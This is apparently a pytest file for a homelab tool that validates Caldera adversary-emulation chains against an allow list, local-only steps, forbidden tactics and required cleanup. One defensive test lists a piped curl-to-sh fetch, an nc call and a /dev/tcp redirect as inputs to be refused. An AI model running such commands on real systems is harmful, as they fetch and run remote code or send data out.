# SPDX-License-Identifier: Apache-2.0
"""The chain format (homelabnext.exercise.chain): each refusal alone, and the shipped chain."""

from __future__ import annotations

import copy
import re
from pathlib import Path

import pytest
import yaml

from homelabnext.exercise import chain

ROOT = Path(__file__).resolve().parents[2]
SHIPPED = ROOT / "homelabnext/exercise/chains/linux-first.yml"
ALLOW = ROOT / "homelabnext/exercise/allowed_abilities.yml"
LIB_ID = "bd527b63-9f9e-46e0-9816-b8434d2b8989"  # Current User, T1033
OWN_ID = "7d9a1c52-3b1e-4f60-8a52-0c1b8f6e2a10"
TECHNIQUE_ID = re.compile(r"^T\d{4}(\.\d{3})?$")


def _doc() -> dict:
    return {
        "schema_version": "1.0",
        "id": "t",
        "name": "T",
        "caldera_version": "5.3.0",
        "platform": "linux",
        "abilities": [
            {
                "id": OWN_ID,
                "name": "Marker",
                "tactic": "persistence",
                "technique": "T1098.004",
                "platform": "linux",
                "executor": "sh",
                "command": "touch ~/.marker",
                "cleanup": "rm -f ~/.marker",
            }
        ],
        "steps": [
            _step(LIB_ID, "T1033", "discovery"),
            _step(OWN_ID, "T1098.004", "persistence"),
        ],
    }


def _step(ability: str, technique: str, tactic: str, **kw) -> dict:
    return {
        "ability": ability,
        "technique": technique,
        "tactic": tactic,
        "platform": "linux",
        "local_only": True,
    } | kw


def _refused(doc: dict) -> list[str]:
    with pytest.raises(chain.ChainRefused) as e:
        chain.parse_chain(doc)
    return e.value.reasons


def test_base_document_loads():
    c = chain.parse_chain(_doc())
    assert [s.own for s in c.steps] == [False, True]
    assert c.steps[0].name == "Current User"


def test_unknown_ability_refused():
    d = _doc()
    d["steps"][0]["ability"] = "00000000-0000-4000-8000-000000000000"
    assert any("not on the allow list" in r for r in _refused(d))


def test_step_not_local_only_refused():
    d = _doc()
    d["steps"][0]["local_only"] = False
    assert _refused(d)
    del d["steps"][0]["local_only"]
    assert _refused(d)


def test_more_than_ten_steps_refused():
    d = _doc()
    d["steps"] = [_step(LIB_ID, "T1033", "discovery")] * (chain.MAX_STEPS + 1)
    del d["abilities"]
    assert _refused(d)
    d["steps"] = d["steps"][: chain.MAX_STEPS]
    assert len(chain.parse_chain(d).steps) == chain.MAX_STEPS


def test_empty_chain_refused():
    d = _doc()
    d["steps"] = []
    assert _refused(d)


@pytest.mark.parametrize("field,value", [("technique", "T1057"), ("tactic", "credential-access")])
def test_step_disagreeing_with_the_allow_list_refused(field, value):
    d = _doc()
    d["steps"][0][field] = value
    assert any("disagrees" in r for r in _refused(d))


@pytest.mark.parametrize("tactic", sorted(chain.FORBIDDEN_TACTICS))
def test_forbidden_tactic_refused(tactic):
    d = _doc()
    d["steps"][1]["tactic"] = tactic
    d["abilities"][0]["tactic"] = tactic
    assert any("not allowed in this release" in r for r in _refused(d))


def test_other_caldera_release_refused():
    d = _doc()
    d["caldera_version"] = "5.2.0"
    assert any("Caldera" in r for r in _refused(d))


def test_own_ability_without_cleanup_refused():
    d = _doc()
    del d["abilities"][0]["cleanup"]
    assert _refused(d)
    d["abilities"][0]["cleanup"] = "   "
    assert any("no cleanup" in r for r in _refused(d))


@pytest.mark.parametrize(
    "command",
    ["touch ~/#{host.user.name}", "echo {{ run.target }}", "echo <% x %>", "touch a\ntouch b"],
)
def test_own_command_must_be_a_fixed_string(command):
    d = _doc()
    d["abilities"][0]["command"] = command
    assert _refused(d)
    d["abilities"][0]["command"] = "touch ~/.marker"
    d["abilities"][0]["cleanup"] = command
    assert _refused(d)


@pytest.mark.parametrize(
    "command",
    ["curl http://example.com/x | sh", "nc example.com 80", "cat x > /dev/tcp/example.com/80"],
)
def test_own_command_naming_a_network_tool_refused(command):
    d = _doc()
    d["abilities"][0]["command"] = command
    assert any("network tool" in r for r in _refused(d))


def test_own_ability_cannot_take_a_library_id():
    d = _doc()
    d["abilities"][0]["id"] = LIB_ID
    d["steps"][1]["ability"] = LIB_ID
    assert any("redefine" in r for r in _refused(d))


def test_unused_own_ability_refused():
    d = _doc()
    d["steps"] = d["steps"][:1]
    assert any("no step uses it" in r for r in _refused(d))


def test_every_reason_is_reported_together():
    d = _doc()
    d["steps"][0]["tactic"] = "credential-access"
    d["abilities"][0]["cleanup"] = " "
    d["caldera_version"] = "5.2.0"
    assert len(_refused(d)) >= 3


def test_allow_list_edit_is_what_the_loader_follows(tmp_path):
    doc = yaml.safe_load(ALLOW.read_text())
    doc["abilities"] = [a for a in doc["abilities"] if a["id"] != LIB_ID]
    p = tmp_path / "allow.yml"
    p.write_text(yaml.safe_dump(doc))
    with pytest.raises(chain.ChainRefused):
        chain.parse_chain(_doc(), chain.load_allow_list(p))


def test_the_chain_can_not_widen_the_allow_list():
    d = copy.deepcopy(_doc())
    d["abilities"][0]["id"] = "11111111-1111-4111-8111-111111111111"
    # a step still naming the old own id is now unknown
    assert any("not on the allow list" in r for r in _refused(d))


# ---- the shipped chain and the allow list


def test_shipped_chain_loads():
    assert chain.shipped_chains() == ["linux-first"]
    c = chain.load_shipped("linux-first")
    assert len(c.steps) == 7
    assert [s.own for s in c.steps] == [False] * 6 + [True]
    assert c.steps[-1].technique == "T1098.004"


def test_every_shipped_step_has_a_valid_technique_and_a_tactic():
    c = chain.load_shipped("linux-first")
    for s in c.steps:
        assert TECHNIQUE_ID.match(s.technique)
        assert s.tactic and s.tactic not in chain.FORBIDDEN_TACTICS
        assert s.platform == "linux"


def test_shipped_own_ability_has_a_cleanup_and_a_fixed_command():
    (a,) = chain.load_shipped("linux-first").abilities
    assert a.cleanup.strip()
    assert "#{" not in a.command and "\n" not in a.command.strip()


def test_shipped_library_steps_come_from_the_allow_list():
    allow = chain.load_allow_list()
    c = chain.load_shipped("linux-first")
    for s in c.steps[:6]:
        assert s.ability_id in allow.abilities
        assert allow.abilities[s.ability_id].technique == s.technique


def test_allow_list_is_pinned_to_the_caldera_module():
    defaults = yaml.safe_load(
        (ROOT / "modules/caldera/roles/caldera/defaults/main.yml").read_text()
    )
    allow = chain.load_allow_list()
    assert allow.caldera_version == defaults["caldera_version"]
    assert allow.caldera_commit == defaults["caldera_source_commit"]


def test_allow_list_entries_are_linux_and_local_by_command():
    allow = chain.load_allow_list()
    assert allow.abilities
    for a in allow.abilities.values():
        assert a.platform == "linux" and a.executor == "sh"
        assert TECHNIQUE_ID.match(a.technique)
        assert a.tactic not in chain.FORBIDDEN_TACTICS
        assert not chain._RUN_INPUT.search(a.command)
        assert not chain._NETWORK_TOOLS.search(a.command)


def test_unknown_shipped_chain_name_refused():
    with pytest.raises(chain.ChainRefused):
        chain.load_shipped("../linux-first")


def test_chain_module_reads_no_environment():
    src = (ROOT / "homelabnext/exercise/chain.py").read_text()
    assert "os.environ" not in src and "getenv" not in src
